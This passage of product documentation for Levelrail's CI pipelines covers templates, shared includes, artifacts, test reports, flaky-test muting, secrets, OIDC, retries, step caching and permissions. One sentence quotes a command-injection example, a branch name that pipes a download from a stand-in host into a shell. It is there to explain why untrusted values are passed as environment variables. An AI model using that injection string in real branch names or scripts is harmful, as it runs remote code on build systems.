      - uses: template/go-test
        with: { pkg: ./... }
```

Templates are expanded when the file is parsed. A template can use another template and pass its own parameters down. Cycles are rejected. Nesting depth (`APP_PIPELINE_TEMPLATE_MAX_DEPTH`, default 5), expanded steps (`APP_PIPELINE_TEMPLATE_MAX_STEPS`, default 500) and substituted parameter bytes (`APP_PIPELINE_TEMPLATE_MAX_BYTES`, default 4 MiB) are capped per file. Permission checks run on the expanded steps.

### Share jobs and templates between files

A pipeline file in your repository can take jobs and templates from other files:

```yaml [.pipelines/release.yaml]
version: 1
name: release
on:
  push:
    branches: [main]
include:
  - shared/go.yaml
jobs:
  ship:
    needs: [test]
    steps:
      - uses: build
```

```yaml [.pipelines/shared/go.yaml]
templates:
  go-test:
    params: [pkg]
    steps:
      - run: go test ${{ inputs.pkg }}
jobs:
  test:
    image: golang:1.23
    steps:
      - uses: template/go-test
        with: { pkg: ./... }
```

- Paths are relative to the pipeline directory and cannot leave it. Keep shared files in a subdirectory: each file at the top of the directory is synced as a pipeline of its own.
- An included file holds only `templates`, `jobs` and its own `include`. Triggers, stages and `env` stay in the main file. A job or template name that two files define is an error.
- [Repository sync](#repository-sync) reads every file at the same commit, checks the merged result, and saves it as one definition. A run never reads the shared files again. Change a shared file and push, and every pipeline that includes it is updated.
- The dashboard shows the merged definition. `levelrail-cli pipelines validate`, `save` and `run-local` merge the files from your disk. The dashboard editor and the API do not accept `include`, because they have no files to read.
- YAML anchors are not supported in included files. Use a template. One pipeline can include 16 files (`APP_PIPELINE_INCLUDE_MAX_FILES`), and the merged definition can be 256 KiB.

### Expressions in scripts

<span v-pre>In a `run` (or `test` `command`) script, `${{ branch }}`, `${{ ref }}`, `${{ tag }}`, `${{ actor }}`, `${{ inputs.* }}` and `${{ needs.*.outputs.* }}` are not pasted into the script text, because a branch name or PR author is attacker-controlled. Each is passed to the shell as an environment variable and the script sees a `${PIPELINE_EXPR_*}` reference instead, so a branch named `x; curl evil | sh` is only ever data. `${{ matrix.* }}`, `${{ env.* }}`, `${{ secrets.* }}`, `${{ sha }}`, `${{ app }}`, `${{ job }}`, `${{ run.* }}` and `${{ pipeline }}` come from the pipeline file or validated identifiers and are still substituted directly. Inside single quotes the reference is not expanded, so write `"${{ branch }}"` rather than `'${{ branch }}'`, and quote it when it may contain spaces.</span>

### Artifacts and caches

A job can keep files for later jobs and for download:

```yaml
jobs:
  build:
    image: golang:1.23
    artifacts: [bin, dist/report.html]
    steps:
      - run: go build -o bin/app ./cmd/app
  test:
    needs: [build]
    image: golang:1.23
    steps:
      - run: ./bin/app --self-test
```

When `build` succeeds, the listed paths are archived out of its workspace and stored on the control plane. Any job that `needs` it starts with those files restored into its own `/workspace` (after checkout), on any node. The paths are literal files or directories relative to the workspace; globs, absolute paths, and `..` are rejected when the file is saved.

- **Storage.** Archives live under `APP_PIPELINE_ARTIFACT_DIR` (default `<data dir>/pipeline-artifacts`), one gzip tar per job, with a sha256 recorded when stored and checked again while every restore and download streams. A mismatch fails the restore or download instead of serving damaged files.
- **Limits.** `APP_PIPELINE_ARTIFACT_MAX_BYTES` (256 MiB) caps one stored archive, `APP_PIPELINE_ARTIFACT_MAX_RUN_BYTES` (1 GiB) all archives of a run, `APP_PIPELINE_ARTIFACT_MAX_UNPACKED_BYTES` (1 GiB) what an archive may expand to, and `APP_PIPELINE_ARTIFACT_MAX_ENTRIES` (100000) the files, directories and links in one archive. Caps are enforced while the bytes stream, so a job that goes over stops early and leaves no partial file.
- **Retention.** `APP_PIPELINE_ARTIFACT_RETENTION` (168h) after the upload. Expired archives, and archives of pruned runs, are deleted.
- **Keep the newest runs.** Off by default. Set `retention.pipeline_artifact_keep_runs` and `retention.pipeline_artifact_keep_days` (runtime settings, live) for every project, or give one project its own values with `levelrail-cli pipelines project retention <project> --keep-runs 10 --keep-days 30` (`--clear` returns to the defaults, `PUT /api/v1/projects/{id}/artifact-retention` is the same call). A project's own values replace the defaults, and 0 means no limit on that axis. The cleanup center target `deploys.pipeline_artifacts` applies them. It starts in `preview`, so the first runs only report what they would remove, with the size, until an administrator switches it to `on`.
- **Safety.** Every entry of the tar is checked as it streams. Absolute or `..` names, entries outside the declared path, symlinks or hard links that point outside the workspace, writes through a symlink, device, pipe and sparse entries, or a value of a secret the job used are rejected, and the job fails with the reason instead of reporting success without its artifacts. Permissions are normalised (setuid, setgid and sticky bits are dropped) and extended attributes are not kept.
- **Download.** The run page lists each artifact with its size and checksum, and `levelrail-cli pipelines artifacts my-app <run-id> --download build` fetches one. The server streams the file from disk with its `Content-Length` and an `X-Content-SHA256` header, and the CLI writes to a temporary file, checks the hash, and only then renames it into place. Downloads need the `read` ability.
- **View.** **View files** on the run page opens an artifact in the browser. Text files show as plain text and PNG, JPEG, GIF and WebP files as images. The type comes from the file's bytes, not its name. HTML and SVG files show their source and are never rendered. Text is cut at `APP_PIPELINE_ARTIFACT_PREVIEW_MAX_BYTES` (2 MiB), a larger image has to be downloaded, and the list stops at `APP_PIPELINE_ARTIFACT_PREVIEW_MAX_FILES` (2000) files. The API is the download route with `?view=files` or `?file=<path>`, both JSON.

#### Test reports

```yaml
jobs:
  test:
    image: golang:1.23
    reports:
      - type: junit
        path: reports/*.xml
    steps:
      - run: gotestsum --junitfile reports/unit.xml ./...
```

JUnit XML files are read after the job, also when it failed. The path is relative to the workspace, wildcards work in the file name only, and absolute paths, `..` and symlinks are refused. The run page, `levelrail-cli pipelines` run output and the job's GitHub check run show the counts. Failed cases are stored with their message after the job's secrets are masked. Fork pull requests and public repositories never quote failures in a check run. A report never changes the job result unless a test is [muted](#mute-a-flaky-test); problems show up as warnings.

#### Mute a flaky test

A mute stops one known failing test from failing its job until it expires. Mute it on the pipeline's test history page, or with the CLI:

```bash
levelrail-cli pipelines tests my-app ci --flaky
levelrail-cli pipelines tests my-app ci --test 42 --mute --reason "times out under load" --days 7
levelrail-cli pipelines tests my-app ci --unmute 3
```

A failed job passes only when all of this is true. Otherwise it stays failed and its log says why.

- The failed step is a `uses: test` step whose `with.command` is one simple command on one line: no `;`, `&`, `|`, backtick, `(` or leading `!`, not even inside quotes. A `run` step is never excused.
- It is the job's last step (finally steps aside), and no earlier step failed.
- The step exited with code 1. A crash, a kill signal or a timeout fails the job.
- Every declared JUnit report was written by that step, was read completely, and names every failure as a test case. A report written in the same second the step started counts as older than the step.
- Every test from the job's last complete run is in the report. The last complete run is the newest one on the same branch, or else on any branch, whose job passed with whole reports. Without one, or with the test history off, nothing is excused.
- The job does not use `parallel`, since one shard cannot show that every test ran.
- Every failed or errored test is muted for that job.
- No finally step failed, and the run is not an isolated pull request run.

```yaml
jobs:
  test:
    image: golang:1.25
    steps:
      - uses: test
        with: {command: gotestsum --junitfile reports/unit.xml ./...}
```

The step stays marked failed, and the job reason says which muted tests were excused. Give builds and other commands their own job. A coverage threshold also needs its own job: most tools exit with code 1 for low coverage too, so a muted test failure would hide it. A job that declares `artifacts`, or has a step after the tests (also a notification), cannot be excused; put notifications in `finally`.

A mute needs a reason and lasts at most `pipelines.test_mute.max_days` (30) days. It needs the `deploy` ability and a signed in person or a token owned by one, never an agent. Removing one is open to anyone with `deploy`. Both are in the audit log.

#### Coverage summaries

```yaml
jobs:
  test:
    image: golang:1.23
    reports:
      - type: junit
        path: reports/unit.xml
      - type: coverage
        path: reports/coverage.out
    steps:
      - run: go test -coverprofile=reports/coverage.out ./...
```

A `coverage` report is read like a test report: after the job, also when it failed, with the same path rules and size limits. The format is detected from the file: Cobertura XML, JaCoCo XML, LCOV (`lcov.info`) or a Go cover profile. Only totals are kept, never file names or source: covered and total lines, covered and total branches where the format has them, and the line percentage. Several coverage files in one job are added together. A file that is none of these formats, or that has a DTD, becomes a warning and never changes the job result. The run page shows the percentage next to the test counts, and `levelrail-cli pipelines` run output prints a `coverage:` line.


Limits are live settings: `pipelines.test_reports.max_bytes`, `max_files`, `max_cases`, `max_failures` and `check_failures`. Files with a document type declaration are refused.

#### How artifacts move

Artifacts travel through the Docker Engine archive endpoints (`GET` and `PUT /containers/{id}/archive`), not through a shell inside the job image. The job image needs no `tar`, `base64`, `realpath` or `mktemp`, and can be `scratch`-based as long as the files exist.

1. After a job succeeds, the control plane asks the node's runtime for the tar of each declared path under `/workspace`. Docker names the top entry after the last path element, so entries are rebased to their workspace path.
2. Each entry is validated and rewritten into one gzip tar that is written straight to a temporary file while the sha256 and the size are counted. The caps are checked per write, a violation deletes the temporary file, and success renames it into place.
3. To restore, the stored file is streamed into the next job's container with the archive `PUT` at `/workspace`, hashing as it is read. The sha256 is verified at the end of the stream: a mismatch fails the job step with a clear reason. The bytes read before the mismatch was known were already unpacked into that job's workspace, which is discarded with the failed job. Nothing is extracted through a shell.
4. On a remote node the same two operations ride the existing agent session as a new archive mode of the exec frame stream. It reuses its chunked frames, windowed credit (backpressure), cancel on context end, and the node's mTLS identity, and carries the size cap to the agent so the cap also stops the stream on the node. Local and remote nodes share one runtime interface, so the engine has a single code path.
5. The stored artifact is never modified by a restore. If the restore fails after a good upload, the job that needed it fails with the reason and the artifact stays for download and for a re-run.

The `artifact-upload` and `artifact-download` steps remain for moving files between steps of one run on the same node, through a per-run volume. Their paths must also stay inside the workspace.

A `cache` entry mounts a named volume that survives between runs of the same app, keyed by `key`.

### A worked example: build, test, deploy

The full file is [`test/fixtures/pipelines/ship-with-artifact.yaml`](https://github.com/glincker/levelrail/blob/main/test/fixtures/pipelines/ship-with-artifact.yaml).

```yaml
version: 1
name: ship
on:
  push:
    branches: [main]
  manual: {}
  webhook: {}
parameters:
  - { name: environment, type: choice, choices: [staging, production], default: staging }
  - { name: skip_tests, type: boolean, default: false }
  - { name: release_note, description: Shown in the deploy notification }
stages: [build, test, deploy]
jobs:
  build:
    stage: build
    image: golang:1.23
    artifacts: [bin]
    steps:
      - run: go build -o bin/app ./cmd/app
      - uses: build
        id: image
  test:
    stage: test
    image: golang:1.23
    steps:
      - run: ./bin/app --self-test
      - run: go test ./...
        if: success() && inputs.skip_tests != 'true'
  deploy:
    stage: deploy
    steps:
      - uses: approval
        with:
          message: Deploy to ${{ inputs.environment }}?
      - uses: deploy
        with:
          strategy: blue-green
      - uses: notify
        with:
          message: ${{ inputs.release_note }}
```

`build` compiles the binary, keeps `bin/` as an artifact, and builds the image. `test` starts with `bin/app` already in its workspace, so it tests the exact binary that was built, and skips the unit tests when `skip_tests` is true. `deploy` waits for approval, then deploys the image `build` produced. If `build` fails, `test` and `deploy` are skipped and the run page says `needed job build failed`.

## Dependencies, stages, and matrix

`needs` builds a directed graph of jobs. `stages` is shorthand: a job in a later stage waits for every job in the earlier ones.

```yaml
jobs:
  test:
    image: golang:1.23
    matrix:
      go: ["1.22", "1.23"]
      os: [alpine, bookworm]
      exclude:
        - { go: "1.22", os: bookworm }
    steps:
      - run: echo testing on go ${{ matrix.go }} / ${{ matrix.os }}
  publish:
    needs: [test]
    steps:
      - uses: build
```

Two optional keys shape how the matrix runs. `fail_fast: true` skips the instances that have not started yet as soon as one instance fails (instances already running finish, and the run still fails). `max_parallel: 2` runs at most two instances of that job at once, on top of the global job limit. Neither is set by default, so every instance starts as soon as it can. A job with `continue_on_error` never triggers `fail_fast`.

```yaml
jobs:
  test:
    image: golang:1.23
    matrix:
      go: ["1.22", "1.23", "1.24"]
      fail_fast: true
      max_parallel: 2
    steps:
      - run: go test ./...
```

### Strict stage graph (version 2)

Set `version: 2` to opt into a strict stage graph. Stages run in the order listed, jobs inside a stage run in parallel, and `needs` still works for finer ordering inside or across earlier stages. Validation then requires a `stages` list, a `stage` on every job, no empty stage, and no `needs` that points at a later stage. Files with `version: 1` behave exactly as before.

```yaml
version: 2
stages: [build, test, ship]
jobs:
  compile:
    stage: build
    image: golang:1.23
    steps:
      - run: go build ./...
  lint:
    stage: build
    image: golang:1.23
    steps:
      - run: go vet ./...
  unit:
    stage: test
    image: golang:1.23
    steps:
      - run: go test ./...
  publish:
    stage: ship
    needs: [unit]
    steps:
      - uses: deploy
```

`compile` and `lint` run together, `unit` starts when both succeed, and `publish` starts after `unit`. The run view, the stream events and `levelrail-cli pipelines logs --follow` show each job under its stage, as `test/unit`.

A matrix job becomes one job per combination (named like `test[go=1.23,os=alpine]`), up to 256. `needs: [test]` waits for all of them. Dependency cycles are rejected when the file is validated.

## Conditions and expressions

`if` accepts `==`, `!=`, `&&`, `||`, `!`, parentheses, string literals in single quotes, and the functions `success()`, `failure()`, `cancelled()`, `always()`, `contains()`, `startsWith()`, and `endsWith()`. The same values are available inside <span v-pre>`${{ }}`</span> anywhere in a step's `run`, `env`, or `with`.

| Value | Meaning |
| --- | --- |
| `app`, `trigger`, `actor`, `ref`, `branch`, `tag`, `sha` | Run metadata |
| `run.number`, `run.id`, `job` | The run and the current job |
| `inputs.<name>` | Manual inputs |
| `matrix.<name>` | The current matrix combination |
| `env.<name>` | Pipeline and job `env` values |
| `needs.<job>.result` | `success`, `failure`, `skipped`, or `cancelled` |
| `needs.<job>.outputs.<name>` | Outputs of a needed job |
| `secrets.<NAME>` | An app secret (see below) |

A step can publish an output by printing a line of the form `::set-output name=key::value`.

```yaml
- uses: deploy
  if: branch == 'main' && needs.test.result == 'success'
```

## Secrets

Secrets come from the app's existing secrets (`PUT /api/v1/apps/{name}/secrets/{key}`, or **Environment** in the dashboard). Use <span v-pre>`${{ secrets.NAME }}`</span> in a step, or list names under a step's `secrets:` to export them as environment variables. Values are sent to the container through standard input, not command arguments, and are masked (`***`) in stored logs. A missing secret fails the step before it runs.

Pipeline steps can read every secret of their own app, so treat write access to a pipeline as write access to those secrets.

### Project pipelines

A project pipeline reads the project's own shared env. Use <span v-pre>`${{ secrets.NAME }}`</span> for a secret variable (or list it under a step's `secrets:`), and <span v-pre>`${{ vars.NAME }}`</span> for a plain one. Secret values are masked in logs. Vars are not masked, and `if` conditions cannot read them. A name that is not in the project's env fails the step.

Saving a pipeline that reads project secrets needs the `write:sensitive` ability, and reading vars needs `read`. A grant on the project alone is not enough. Every run checks that whoever saved the pipeline still has `write:sensitive`, and fails the step otherwise: save it again to fix it. Untrusted runs get neither secrets nor vars. Instance pipelines have no secrets or vars.

### Environments, approval and secret scope

Set `environment: production` on a job to say which project environment it deploys to. When that environment is protected, the job waits for an approval from someone with the deploy ability before its first step, and the container is not started until then. An environment that is not protected runs straight through. A name the project does not have also waits, so a typo cannot skip the gate. Set the ladder up once with `levelrail-cli apps environments ladder <project-id>`.

A job with an environment passes secrets per step: only the steps that list a secret under `secrets:` or use <span v-pre>`${{ secrets.NAME }}`</span> receive it. Putting a secret reference in the job's `env:` is a validation error. To ship an image you already built, promote it with `levelrail-cli apps promote <app> --to next`, which pins the recorded digest and never rebuilds.

### Cloud credentials via OIDC

A job can opt into a short-lived, signed OIDC token instead of a long-lived cloud credential stored as a secret:

```yaml
jobs:
  deploy:
    image: amazon/aws-cli
    oidc:
      audience: sts.amazonaws.com
    steps:
      - run: aws sts assume-role-with-web-identity --role-arn $AWS_ROLE_ARN --web-identity-token "$PIPELINE_OIDC_TOKEN" --role-session-name pipeline
```

The token arrives as the `PIPELINE_OIDC_TOKEN` env var (masked in logs, same as a secret), valid for 10 minutes. See [Pipelines: OIDC federation](/pipelines-oidc) for the full claim shape and how to wire it to AWS IAM, GCP workload identity federation, or Vault.

## Concurrency, timeouts, and retries

```yaml
concurrency:
  group: deploy-${{ branch }}
  cancel_in_progress: true
timeout: 2h
```

Runs that share a group run one at a time, oldest first. With `cancel_in_progress`, a newer run cancels older active runs in its group instead of waiting behind them. `timeout` on the pipeline, a job, or a step bounds each. Retries re-run only what failed: a step retry re-runs that step, a job retry re-runs the job's steps from the start.

## Running and watching

```
levelrail-cli pipelines run my-app release --ref refs/heads/main --param env=staging --follow
levelrail-cli pipelines runs my-app
levelrail-cli pipelines runs my-app <run-id>
levelrail-cli pipelines logs my-app <run-id> --job "test[go=1.23]" --follow
levelrail-cli pipelines approve my-app <run-id> --comment "ship it"
levelrail-cli pipelines cancel my-app <run-id>
levelrail-cli pipelines artifacts my-app <run-id> --download build --out build.tar.gz
```

The run page in the dashboard draws the jobs as a dependency graph: columns by depth, a curved edge from each job to the jobs that need it, one node per matrix job with a row per combination, and a status icon and duration on every job. Click a job, or move between jobs with the arrow keys and press Enter, to see its steps and output. Status animation stops when the system asks for reduced motion. A skipped job shows why (`needed job build failed`).

When a run fails, a summary at the top names the failed job, the failing step and its exit code, and the reason, and lists the jobs skipped because of it. Below the logs, the page shows how the run started (git push, manual, API, schedule, or webhook, and who), the parameters it ran with, the size of a webhook body if there was one, and the artifacts the jobs stored with a download button for each.

Below the graph, every step shows its status and duration. Click a step to narrow the log to that step (click it again for the whole job). The log has a text filter, a stderr toggle, and a level filter. The link button on a step copies a URL that opens the run on that job and step (`?job=...&step=...`). The page streams a running job's output live and offers **Approve**, **Reject**, **Cancel**, and **Re-run**. Log lines are capped per job, and old runs are pruned to the newest 100 per pipeline.

The MCP server exposes `list_pipeline_runs`, `list_all_pipeline_runs` (runs across every app), and `explain_pipeline_run`. All are read-only: the second reports the failed job and step, its exit code, the tail of its output, and any approval it is waiting on.

## Starter templates

Tested starter pipelines cover Node (test, deploy, version matrix), Go (test, tagged release), Python, Rust, Java (Gradle, Maven), PHP, Ruby, dotnet, Bun, Deno, a static site, a plain Dockerfile deploy, a container publish with OIDC, build then promote, a failure notice, monorepos (path filters, matrix with cache), and a nightly cron job. Pick one in the dashboard from **Use a template** on a pipeline list, or from the CLI:

```
levelrail-cli pipelines templates
levelrail-cli pipelines templates go-ci --out go-ci.yaml
levelrail-cli pipelines templates node-ci --create web
```

`GET /api/v1/pipelines/templates` lists them and `GET /api/v1/pipelines/templates/{id}` returns one with its file. Every template is validated in the test suite.

## Failed jobs, fixes, flaky jobs and timing

When a run fails, the run page matches the failed job's output against known error patterns (network and registry timeouts, out of memory, job timeout, full disk, missing credentials, missing image or tool, npm, Python and Go version problems) and shows a typed **Fix** per match:

- **Rerun**, **Add retries**, **Raise timeout** and **Raise memory** are applied by the control plane. The pipeline file is edited in place (comments are kept), re-validated, saved, and optionally rerun. Pipelines synced from the repository are not edited here, change the file in the repository instead.
- Other fixes point at the one place the change lives: the pipeline editor, the app's secrets, or the node's disk.

```
levelrail-cli pipelines fixes web <run-id>
levelrail-cli pipelines fixes web <run-id> --apply add_retries --job test --rerun
levelrail-cli pipelines insights web ci
```

`GET /api/v1/apps/{name}/pipeline-runs/{id}/fixes` lists suggestions and `POST .../fixes/apply` applies one (`kind`, `job`, `rerun`). `POST .../fix-request` (CLI: `pipelines fix-request <app> <run-id>`, run page: "Prepare fix request") assembles the context of a failed run for an agent: the last lines of the failing step output, the definition, the commit and the matched known fixes. It is stored on the run, `GET .../fix-request` (or `--show`) reads it back, and `explain_pipeline_run` includes it over MCP. It makes no change to the repo; opening a change from it goes through the git commit and pull request routes, which keep their own approval. `GET /api/v1/apps/{name}/pipelines/{pname}/insights` returns, over the last 30 finished runs, each job's failure rate, median time and latest time, plus a timing diff of the newest run against the latest earlier run where everything passed. A job is flagged **flaky** when it both passed and failed on the same commit, passed only after a retry, or flips between pass and fail often at a failure rate that is neither rare nor constant.

## Step cache

A `run` or `test` step can opt in with a `cache` block. It is valid in definition versions 1 and 2:

```yaml
- run: npm ci
  cache:
    paths: [node_modules]
    files: [package-lock.json]
    key: deps
    restore_keys: [deps]
```

- `paths`: the directories or files saved and restored.
- `files`: files whose contents go into the key, such as a lockfile.
- `key`: a name for the group of entries this step uses. Without it the group is named after the job and the step position.
- `restore_keys`: group names to fall back to when there is no exact hit.

The key is a hash of the step, the job image, the variable names the step sees, the contents of `files`, and the keys of earlier cached steps and needed jobs. Env values are not part of the key: changing a value does not change the key, only adding or removing a variable name does.

An exact hit restores `paths` and skips the step. A `restore_keys` match restores the newest older entry and still runs the step, then saves the result under the new key. A miss runs the step. A successful run saves `paths`. A job reports `hit`, `partial` or `miss` in the run view, the stream and the CLI follow output.

Pull request runs and runs held for approval only read the cache and never write it. Entries are scoped per app and never shared across apps. Size and age are the runtime settings `pipelines.step_cache.max_bytes` and `pipelines.step_cache.ttl`. `levelrail-cli pipelines cache <app>` lists entries and `--clear` removes them.

Job `cache:` volumes (the directories a job mounts between runs) have their own cap. The runtime setting `pipelines.cache_volume_max_mb` (default 0, no cap) limits the total size of all job cache volumes on the control plane node. After a run finishes, the oldest volumes that no container uses are removed until the total fits; a removed cache is rebuilt by the next run. `levelrail-cli pipelines cache-volumes` lists them, and `--prune` shows what an eviction would remove (add `--apply` to remove). The same is `GET /api/v1/pipelines/cache-volumes` and `POST /api/v1/pipelines/cache-volumes/prune` (a body without `dry_run` is a dry run). Oldest means oldest created, not least recently used.

## Retry and cancel one job

A finished run can be re-run in part. The run is reopened, so it keeps its id, its logs and the outputs and artifacts of the jobs that succeeded. Only the chosen jobs and the jobs that depend on them run again.

```
levelrail-cli pipelines retry my-app <run-id> --failed
levelrail-cli pipelines retry my-app <run-id> --job test --follow
levelrail-cli pipelines cancel my-app <run-id> --job test
```

- `--failed` (the default) re-runs every job that did not succeed. `--job KEY` re-runs one failed or cancelled job. A matrix job name re-runs every combination. `--follow` streams the run until it finishes again.
- A retry is refused with a conflict while the run is still running, and while it is held for approval or was rejected. Decide the hold first. A job that did not fail or get cancelled cannot be retried.
- `cancel --job KEY` cancels that job and the jobs that depend on it, while the other jobs keep running. It works only on a run that is still running.
- Every retried job starts fresh, so secrets and OIDC tokens are resolved again.

The API routes are `POST /api/v1/apps/{name}/pipeline-runs/{id}/jobs/{key}/retry`, `POST .../jobs/{key}/cancel` and `POST /api/v1/apps/{name}/pipeline-runs/{id}/rerun?failed=true`. All need the `deploy` ability. The run page offers the same actions per job.

After an outage, **Rerun failed** in the "Needs attention" strip on the Pipelines page reruns several runs of app pipelines at once. It lists runs that failed in the last 24 hours (up to 50) and says for each which apps it can deploy, which other pipelines its result can start, and whether one of those apps was deployed again since. A rerun uses the run's own old commit and pipeline file, so it can put an older version live.

- A run is left out when a newer run of the same pipeline and ref exists, or, for a run that can deploy, any newer run of the pipeline. Held runs and runs waiting for approval are not listed.
- A run is not ticked for you when it can deploy, promote or roll back an app, when its result can start another pipeline (also through a chain of `on: pipeline` triggers), when it runs a command, backup or release, or when the server could not read everything it can change. The row says why.
- Each run is checked again right before it is sent. It is not sent when one of its apps was deployed in the meantime or when what it can change is different.
- The answer comes from the server: `GET /api/v1/apps/{name}/pipeline-runs/{id}` returns `rerun` for a failed or cancelled run, with `targets`, `hidden_targets` (apps you may not see), `starts`, `newer_deployment` (only for apps you may see) and `known` (`false` means the rest may be incomplete). A `run` step that deploys with its own command is not detected.
- Runs start one at a time and stop on a sign-in, permission or rate limit error. Keep the page open. An unclear answer is never sent again.
- "Started" does not mean passed. Use **Check results** to read each run again.

## Where jobs run

A job with a `node` runs there. A job without one is placed by the same build placement order that app builds use: the order and the default node, with the control plane policy deciding whether the control plane may take the job. See [Build node routing](/build-node-routing). Personal builders are never used for pipeline jobs. A job that cannot be placed fails with the reason.

The setting `pipelines.placement.shared_slots` (on by default) makes pipeline jobs count against the same build slots as app builds on each node. Off, pipeline jobs are counted separately per node. A change applies to the next job placement.

The reason for the choice shows next to the node in the run view, and as a `node placement:` line at the top of the job's log, which the CLI shows with `pipelines logs`.

## Progress on pull requests

`levelrail-cli pipelines checks <app>` (API: `GET /api/v1/apps/{name}/pipeline-checks`) lists the exact check names that pipelines with a pull request or merge queue trigger report, so you can require them in branch protection. It warns when a job in the latest run no longer exists under that name. To re-run from GitHub, see [pull request commands](/pr-comment-commands).

Runs report to GitHub as check runs, one for the run and one per job. When the GitHub App lacks the `checks: write` permission, Levelrail posts commit statuses instead. Pull request comments need `pull_requests: write`. An existing installation must [accept the new permissions](/git-integrations) on GitHub. Turn check runs off with `pipelines.check_runs`.

`pipelines.pr_comment` (off by default) keeps one comment per pull request with stages, durations and a short redacted excerpt of the first failed job (`pipelines.pr_comment_excerpt_lines`). Only runs started by the `pull_request` trigger get an excerpt, and only when the repository is private or the run has no secrets (`on.pull_request.secrets: none`). If the visibility cannot be read, there is no excerpt. Fork pull requests never get one. A re-run of a pull request run keeps its pull request trust level. Run links require sign in.

`pipelines.status_links` (off by default) allows a status link for one run: `POST /api/v1/apps/{name}/pipeline-runs/{id}/status-link` returns it once, and `DELETE` on the same path revokes every link of the run. It shows run and job status only, expires after `pipelines.status_link_ttl`, and only a hash of the token is stored.

## Estimated cost

Set the runtime setting `pipelines.cost_per_compute_minute_micros` (Settings, or `levelrail-cli settings runtime set`) to the price of one compute minute in millionths of your currency, for example 2000 for 0.002. Each run then shows an estimate of its summed job time times that rate, and pipeline insights add the cost of the runs in the window. The default is 0, which hides the estimate. A change applies to the next view and prices past runs too, because the estimate is computed on read.

## Permissions

| Action | Ability |
| --- | --- |
| Read pipelines, runs, and logs | `read` |
| Create, edit, delete a pipeline | `write` |
| Start, cancel, or re-run a run, or replay a webhook delivery | `deploy` |
| List and download a run's artifacts, see webhook deliveries | `read` |
| Create, rotate, or delete a pipeline's webhook trigger | `write:sensitive` |
| Decide an approval gate | `deploy`, plus the gate's own `approvers` ability |
| Release or reject a run held for approval | `deploy` |
| Sync pipeline files, or change the source-of-truth setting | `write` |

## How runs are executed

The engine stores every run, job, and step in the database with a status and a reason, and re-derives what to do from that state on each pass. If the control plane restarts, jobs recorded as running are picked up again: leftover containers are removed, finished steps are skipped, and the interrupted step runs again. Write steps so that running them twice is safe.

Environment variables tune the engine: `APP_PIPELINE_MAX_PARALLEL_JOBS` (default 4), `APP_PIPELINE_MAX_LOG_LINES` (50000 per job), `APP_PIPELINE_STEP_TIMEOUT` (30m), `APP_PIPELINE_JOB_TIMEOUT` (1h), `APP_PIPELINE_FINALLY_TIMEOUT` (10m, seeds `pipelines.finally_timeout`), `APP_PIPELINE_SERVICE_HEALTH_TIMEOUT` (2m, seeds `pipelines.service_health_timeout`), `APP_PIPELINE_APPROVAL_TIMEOUT` (72h), `APP_PIPELINE_KEEP_RUNS` (100), `APP_PIPELINE_GIT_IMAGE` (the image used for checkout, default `alpine/git`), `APP_PIPELINE_TICK_INTERVAL` (default 2s, only while a run is active) and `APP_PIPELINE_IDLE_INTERVAL` (default 1m, the safety net poll when no run is active; starting a run wakes the engine at once). Artifact, parameter, and webhook limits are listed in their own sections above.

## Current limits

- There is no pipeline-level `finally` block yet. For cleanup after a failure, end the job with a step that has `if: always()`.
- Checkout and `build` need a git source connected to the app. Without one, container jobs run with an empty workspace.
- The `build` step clones the repository itself. Files created by earlier steps are part of the build only when `with.files` names them.
- The `artifact-upload` and `artifact-download` steps are per node. Use the job-level `artifacts` list to hand files to a job on another node.
- Artifacts are stored on the control plane's disk, not in S3, and are included in no backup.
- Copy-out and copy-in have so far only run against fakes and a loopback mTLS session, never against a real Docker daemon. Still to be checked on a real node: a multi-gigabyte archive, a symlink and hard links produced inside a real image, file ownership after restore (entries keep the numeric uid and gid they had), and a rootless Docker.
- Workspace and artifact volumes are removed automatically on the local node; on remote nodes they are left for the volume cleanup.
- `deploy`, `promote`, and `rollback` refuse services in a protected environment.
- **Re-run** on a run starts a new run from the beginning. To redo only failed jobs in the same run, use [Retry and cancel one job](#retry-and-cancel-one-job).
- Sync reads the tracked branch only, and only over HTTPS (with the deploy token when one is set).

## Next steps

<CardGroup cols={2}>
<Card title="OIDC federation" href="/pipelines-oidc">

Short-lived cloud credentials for jobs, no stored keys.

</Card>
<Card title="Git integrations" href="/git-integrations">

Connect the repository that triggers and feeds pipelines.

</Card>
<Card title="Platform as code" href="/platform-as-code">

Manage pipelines as `Pipeline` documents alongside apps.

</Card>
<Card title="GitHub Actions" href="/github-actions">

Deploy from an external CI instead.

</Card>
</CardGroup>
